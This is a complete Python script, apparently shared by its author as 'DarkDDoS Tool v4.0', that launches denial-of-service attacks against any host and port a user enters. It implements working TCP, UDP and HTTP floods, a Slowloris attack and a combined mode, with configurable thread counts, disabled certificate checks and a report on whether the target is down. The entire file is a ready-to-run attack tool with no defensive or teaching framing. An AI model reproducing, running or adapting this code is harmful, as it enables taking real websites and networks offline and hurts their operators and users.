#!/usr/bin/env python3
"""
██████╗ ██████╗ ██████╗  ██████╗ ███████╗    ████████╗ ██████╗  ██████╗ ██╗     ███████╗
██╔══██╗██╔══██╗██╔══██╗██╔═══██╗██╔════╝    ╚══██╔══╝██╔═══██╗██╔═══██╗██║     ██╔════╝
██║  ██║██║  ██║██████╔╝██║   ██║███████╗       ██║   ██║   ██║██║   ██║██║     ███████╗
██║  ██║██║  ██║██╔══██╗██║   ██║╚════██║       ██║   ██║   ██║██║   ██║██║     ╚════██║
██████╔╝██████╔╝██████╔╝╚██████╔╝███████║       ██║   ╚██████╔╝╚██████╔╝███████╗███████║
╚═════╝ ╚═════╝ ╚═════╝  ╚═════╝ ╚══════╝       ╚═╝    ╚═════╝  ╚═════╝ ╚══════╝╚══════╝

                            Created by: darkboss1bd
                            Version: 4.0
                            Telegram: @darkvaiadmin
"""

import socket
import threading
import time
import random
import sys
import os
import urllib.request
import ssl
from concurrent.futures import ThreadPoolExecutor

class DarkDDoS:
    def __init__(self):
        self.attack_running = False
        self.stats = {
            'requests_sent': 0,
            'successful': 0,
            'failed': 0,
            'start_time': 0
        }
        
        # User Agents for HTTP attacks
        self.user_agents = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Safari/605.1.15",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:90.0) Gecko/20100101 Firefox/90.0",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36"
        ]
        
    def print_banner(self):
        banner = """
\033[1;35m
╔════════════════════════════════════════════════════════════════╗
║ \033[1;36m   ██████╗  █████╗ ██████╗ ██╗  ██╗██████╗  ██████╗ ███████╗ \033[1;35m║
║ \033[1;36m  ██╔════╝ ██╔══██╗██╔══██╗██║ ██╔╝██╔══██╗██╔════╝ ██╔════╝ \033[1;35m║
║ \033[1;36m  ██║  ███╗███████║██████╔╝█████╔╝ ██████╔╝██║  ███╗███████╗ \033[1;35m║
║ \033[1;36m  ██║   ██║██╔══██║██╔══██╗██╔═██╗ ██╔══██╗██║   ██║╚════██║ \033[1;35m║
║ \033[1;36m  ╚██████╔╝██║  ██║██║  ██║██║  ██╗██████╔╝╚██████╔╝███████║ \033[1;35m║
║ \033[1;36m   ╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═════╝  ╚═════╝ ╚══════╝ \033[1;35m║
║                                                                ║
║ \033[1;32m              DDoS Attack Tool v4.0 \033[1;35m                      ║
║ \033[1;33m           Created by: darkboss1bd \033[1;35m                       ║
║ \033[1;34m       Telegram: @darkvaiadmin \033[1;35m                           ║
║ \033[1;36m     Channel: @windowspremiumkey \033[1;35m                         ║
╚════════════════════════════════════════════════════════════════╝
\033[0m"""
        print(banner)

    def show_menu(self):
        menu = """
\033[1;36m
╔════════════════════════════════════════════════════════════════╗
║                      \033[1;33mATTACK METHODS\033[1;36m                          ║
╠════════════════════════════════════════════════════════════════╣
║ \033[1;32m1. TCP FLOOD Attack    (Most Effective) \033[1;36m                    ║
║ \033[1;32m2. HTTP FLOOD Attack   (For Web Servers) \033[1;36m                   ║
║ \033[1;32m3. UDP FLOOD Attack    (Network Flood) \033[1;36m                     ║
║ \033[1;32m4. SLOWLORIS Attack    (Resource Exhaustion) \033[1;36m               ║
║ \033[1;32m5. Mixed Attack        (All Methods Combined) \033[1;36m              ║
║ \033[1;31m6. Exit \033[1;36m                                                   ║
╚════════════════════════════════════════════════════════════════╝
\033[0m"""
        print(menu)

    def get_target_info(self):
        print("\033[1;34m\n[+] Enter Target Information\033[0m")
        target = input("\033[1;32mTarget IP/Hostname: \033[0m").strip()
        
        try:
            port = int(input("\033[1;32mTarget Port (default 80): \033[0m") or "80")
        except:
            port = 80
            
        try:
            threads = int(input("\033[1;32mNumber of Threads (default 500): \033[0m") or "500")
        except:
            threads = 500
            
        try:
            duration = int(input("\033[1;32mAttack Duration in seconds (default 60): \033[0m") or "60")
        except:
            duration = 60
            
        return target, port, threads, duration

    def test_connection(self, target, port):
        try:
            print(f"\033[1;33m[+] Testing connection to {target}:{port}...\033[0m")
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(5)
            result = sock.connect_ex((target, port))
            sock.close()
            
            if result == 0:
                print("\033[1;32m[+] Connection successful! Target is reachable.\033[0m")
                return True
            else:
                print("\033[1;31m[-] Connection failed. Target may be down or blocking connections.\033[0m")
                return False
        except Exception as e:
            print(f"\033[1;31m[-] Connection test error: {str(e)}\033[0m")
            return False

    # ========== TCP FLOOD ATTACK ==========
    def tcp_flood_attack(self, target, port, threads, duration):
        print(f"\033[1;31m\n[+] Starting TCP Flood Attack on {target}:{port}\033[0m")
        print(f"\033[1;33m[+] Threads: {threads} | Duration: {duration}s\033[0m")
        
        self.attack_running = True
        self.stats = {'requests_sent': 0, 'successful': 0, 'failed': 0, 'start_time': time.time()}
        
        def tcp_worker():
            while self.attack_running and (time.time() - self.stats['start_time']) < duration:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    sock.settimeout(3)
                    sock.connect((target, port))
                    
                    # Send multiple packets per connection
                    for _ in range(10):
                        try:
                            packet = random._urandom(1024)  # 1KB random data
                            sock.send(packet)
                            self.stats['requests_sent'] += 1
                            self.stats['successful'] += 1
                        except:
                            self.stats['failed'] += 1
                            break
                    
                    sock.close()
                    time.sleep(0.01)  # Small delay
                    
                except Exception as e:
                    self.stats['failed'] += 1
                    self.stats['requests_sent'] += 1
        
        # Start threads
        with ThreadPoolExecutor(max_workers=threads) as executor:
            for _ in range(threads):
                executor.submit(tcp_worker)
            
            # Monitor progress
            self.monitor_progress(duration)
        
        self.attack_running = False

    # ========== HTTP FLOOD ATTACK ==========
    def http_flood_attack(self, target, port, threads, duration):
        print(f"\033[1;31m\n[+] Starting HTTP Flood Attack on {target}:{port}\033[0m")
        print(f"\033[1;33m[+] Threads: {threads} | Duration: {duration}s\033[0m")
        
        self.attack_running = True
        self.stats = {'requests_sent': 0, 'successful': 0, 'failed': 0, 'start_time': time.time()}
        
        # Create SSL context to avoid certificate verification
        ssl_context = ssl.create_default_context()
        ssl_context.check_hostname = False
        ssl_context.verify_mode = ssl.CERT_NONE
        
        def http_worker():
            while self.attack_running and (time.time() - self.stats['start_time']) < duration:
                try:
                    # Prepare headers
                    headers = {
                        'User-Agent': random.choice(self.user_agents),
                        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                        'Accept-Language': 'en-US,en;q=0.5',
                        'Accept-Encoding': 'gzip, deflate',
                        'Connection': 'keep-alive',
                        'Cache-Control': 'no-cache'
                    }
                    
                    # Build URL
                    if port == 443:
                        url = f"https://{target}/"
                    else:
                        url = f"http://{target}:{port}/"
                    
                    # Create request
                    req = urllib.request.Request(url, headers=headers)
                    
                    # Send request
                    if port == 443:
                        response = urllib.request.urlopen(req, timeout=5, context=ssl_context)
                    else:
                        response = urllib.request.urlopen(req, timeout=5)
                    
                    response.read()
                    response.close()
                    
                    self.stats['requests_sent'] += 1
                    self.stats['successful'] += 1
                    
                    time.sleep(0.05)  # Small delay between requests
                    
                except Exception as e:
                    self.stats['failed'] += 1
                    self.stats['requests_sent'] += 1
        
        # Start threads
        with ThreadPoolExecutor(max_workers=threads) as executor:
            for _ in range(threads):
                executor.submit(http_worker)
            
            # Monitor progress
            self.monitor_progress(duration)
        
        self.attack_running = False

    # ========== UDP FLOOD ATTACK ==========
    def udp_flood_attack(self, target, port, threads, duration):
        print(f"\033[1;31m\n[+] Starting UDP Flood Attack on {target}:{port}\033[0m")
        print(f"\033[1;33m[+] Threads: {threads} | Duration: {duration}s\033[0m")
        
        self.attack_running = True
        self.stats = {'requests_sent': 0, 'successful': 0, 'failed': 0, 'start_time': time.time()}
        
        def udp_worker():
            while self.attack_running and (time.time() - self.stats['start_time']) < duration:
                try:
                    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    
                    # Send UDP packets
                    for _ in range(100):  # Send multiple packets per iteration
                        data = random._urandom(1024)  # 1KB random data
                        sock.sendto(data, (target, port))
                        self.stats['requests_sent'] += 1
                        self.stats['successful'] += 1
                    
                    sock.close()
                    time.sleep(0.01)
                    
                except Exception as e:
                    self.stats['failed'] += 1
                    self.stats['requests_sent'] += 1
        
        # Start threads
        with ThreadPoolExecutor(max_workers=threads) as executor:
            for _ in range(threads):
                executor.submit(udp_worker)
            
            # Monitor progress
            self.monitor_progress(duration)
        
        self.attack_running = False

    # ========== SLOWLORIS ATTACK ==========
    def slowloris_attack(self, target, port, threads, duration):
        print(f"\033[1;31m\n[+] Starting Slowloris Attack on {target}:{port}\033[0m")
        print(f"\033[1;33m[+] Threads: {threads} | Duration: {duration}s\033[0m")
        
        self.attack_running = True
        self.stats = {'requests_sent': 0, 'successful': 0, 'failed': 0, 'start_time': time.time()}
        
        def slowloris_worker():
            sockets = []
            
            try:
                # Create multiple partial connections
                for i in range(200):  # 200 sockets per thread
                    if not self.attack_running:
                        break
                        
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(4)
                        sock.connect((target, port))
                        
                        # Send partial HTTP request
                        partial_request = f"GET / HTTP/1.1\r\nHost: {target}\r\n"
                        partial_request += "User-Agent: {}\r\n".format(random.choice(self.user_agents))
                        partial_request += "Content-Length: 42\r\n"
                        sock.send(partial_request.encode())
                        
                        sockets.append(sock)
                        self.stats['requests_sent'] += 1
                        self.stats['successful'] += 1
                        
                    except Exception as e:
                        self.stats['failed'] += 1
                        self.stats['requests_sent'] += 1
                
                # Keep connections alive
                start_time = time.time()
                while self.attack_running and (time.time() - start_time) < duration:
                    for sock in sockets:
                        try:
                            # Send keep-alive headers slowly
                            keep_alive = "X-a: b\r\n"
                            sock.send(keep_alive.encode())
                            time.sleep(10)  # Send very slowly
                        except:
                            sockets.remove(sock)
                            self.stats['failed'] += 1
                    
                    time.sleep(1)
                
            finally:
                # Close all sockets
                for sock in sockets:
                    try:
                        sock.close()
                    except:
                        pass
        
        # Start threads
        with ThreadPoolExecutor(max_workers=threads) as executor:
            for _ in range(threads):
                executor.submit(slowloris_worker)
            
            # Monitor progress
            self.monitor_progress(duration)
        
        self.attack_running = False

    # ========== MIXED ATTACK ==========
    def mixed_attack(self, target, port, threads, duration):
        print(f"\033[1;31m\n[+] Starting Mixed Attack on {target}:{port}\033[0m")
        print(f"\033[1;33m[+] Threads: {threads} | Duration: {duration}s\033[0m")
        
        self.attack_running = True
        self.stats = {'requests_sent': 0, 'successful': 0, 'failed': 0, 'start_time': time.time()}
        
        # Distribute threads among different attack methods
        tcp_threads = threads // 3
        http_threads = threads // 3
        udp_threads = threads // 3
        slowloris_threads = threads - (tcp_threads + http_threads + udp_threads)
        
        def start_attack_method(method, t_count):
            if method == 'tcp':
                self.tcp_flood_attack(target, port, t_count, duration)
            elif method == 'http':
                self.http_flood_attack(target, port, t_count, duration)
            elif method == 'udp':
                self.udp_flood_attack(target, port, t_count, duration)
            elif method == 'slowloris':
                self.slowloris_attack(target, port, t_count, duration)
        
        # Start all attacks simultaneously
        attack_threads = []
        
        if tcp_threads > 0:
            t = threading.Thread(target=start_attack_method, args=('tcp', tcp_threads))
            t.daemon = True
            t.start()
            attack_threads.append(t)
        
        if http_threads > 0:
            t = threading.Thread(target=start_attack_method, args=('http', http_threads))
            t.daemon = True
            t.start()
            attack_threads.append(t)
        
        if udp_threads > 0:
            t = threading.Thread(target=start_attack_method, args=('udp', udp_threads))
            t.daemon = True
            t.start()
            attack_threads.append(t)
        
        if slowloris_threads > 0:
            t = threading.Thread(target=start_attack_method, args=('slowloris', slowloris_threads))
            t.daemon = True
            t.start()
            attack_threads.append(t)
        
        # Monitor progress
        self.monitor_progress(duration)
        
        # Wait for all attacks to complete
        for t in attack_threads:
            t.join()
        
        self.attack_running = False

    def monitor_progress(self, duration):
        """Monitor attack progress"""
        start_time = time.time()
        
        try:
            while self.attack_running and (time.time() - start_time) < duration:
                elapsed = time.time() - self.stats['start_time']
                total = self.stats['requests_sent']
                success = self.stats['successful']
                failed = self.stats['failed']
                
                if elapsed > 0:
                    rps = total / elapsed
                else:
                    rps = 0
                
                progress = (elapsed / duration) * 100
                
                print(f"\033[1;36m[Attack] Time: {elapsed:.1f}s | Progress: {progress:.1f}% | "
                      f"Requests: {total} | OK: {success} | Fail: {failed} | RPS: {rps:.1f}\033[0m", end='\r')
                
                time.sleep(0.5)
                
        except KeyboardInterrupt:
            print(f"\n\033[1;33m[!] Attack stopped by user\033[0m")
            self.attack_running = False

    def show_results(self):
        """Show attack results"""
        total_time = time.time() - self.stats['start_time']
        total_requests = self.stats['requests_sent']
        successful = self.stats['successful']
        failed = self.stats['failed']
        
        print("\n\033[1;35m" + "="*60)
        print("                  ATTACK RESULTS")
        print("="*60 + "\033[0m")
        
        print(f"\033[1;32mTotal Duration: {total_time:.1f} seconds\033[0m")
        print(f"\033[1;32mTotal Requests: {total_requests}\033[0m")
        print(f"\033[1;32mSuccessful: {successful}\033[0m")
        print(f"\033[1;31mFailed: {failed}\033[0m")
        
        if total_time > 0:
            rps = total_requests / total_time
            print(f"\033[1;33mRequests Per Second: {rps:.1f}\033[0m")
        
        # Effectiveness analysis
        if successful > 1000:
            print("\033[1;31m💀 Target is likely DOWN or heavily stressed!\033[0m")
        elif successful > 100:
            print("\033[1;33m⚠️  Target is under moderate stress\033[0m")
        else:
            print("\033[1;36mℹ️  Target may be protected or unreachable\033[0m")
        
        print("\033[1;35m" + "="*60 + "\033[0m")

    def run(self):
        """Main program loop"""
        self.print_banner()
        
        while True:
            try:
                self.show_menu()
                choice = input("\033[1;34mSelect attack method (1-6): \033[0m").strip()
                
                if choice == '6':
                    print("\033[1;32m[+] Thank you for using DarkDDoS Tool!\033[0m")
                    print("\033[1;36m[+] Telegram: @darkvaiadmin\033[0m")
                    break
                
                if choice not in ['1', '2', '3', '4', '5']:
                    print("\033[1;31m[-] Invalid choice! Please select 1-6\033[0m")
                    continue
                
                # Get target information
                target, port, threads, duration = self.get_target_info()
                
                # Test connection first
                if not self.test_connection(target, port):
                    continue
                
                # Confirm attack
                confirm = input(f"\033[1;31mStart attack on {target}:{port}? (y/N): \033[0m").lower()
                if confirm != 'y':
                    print("\033[1;33m[!] Attack cancelled\033[0m")
                    continue
                
                print(f"\033[1;31m\n[!] ATTACK STARTING IN 3 SECONDS...\033[0m")
                time.sleep(1)
                print("\033[1;33m[!] 2...\033[0m")
                time.sleep(1)
                print("\033[1;32m[!] 1...\033[0m")
                time.sleep(1)
                print("\033[1;31m[!] LAUNCHING ATTACK!\033[0m\n")
                
                # Start selected attack
                start_time = time.time()
                
                if choice == '1':
                    self.tcp_flood_attack(target, port, threads, duration)
                elif choice == '2':
                    self.http_flood_attack(target, port, threads, duration)
                elif choice == '3':
                    self.udp_flood_attack(target, port, threads, duration)
                elif choice == '4':
                    self.slowloris_attack(target, port, threads, duration)
                elif choice == '5':
                    self.mixed_attack(target, port, threads, duration)
                
                # Show results
                self.show_results()
                
                # Wait before next operation
                input("\033[1;34mPress Enter to continue...\033[0m")
                
            except KeyboardInterrupt:
                print(f"\n\033[1;33m[!] Program interrupted by user\033[0m")
                break
            except Exception as e:
                print(f"\033[1;31m[-] Error: {str(e)}\033[0m")
                continue

if __name__ == "__main__":
    # Check if running as root (for better performance)
    if os.name != 'nt' and os.geteuid() != 0:
        print("\033[1;33m[!] Warning: Running without root privileges may limit performance\033[0m")
    
    # Create and run the tool
    tool = DarkDDoS()
    tool.run()
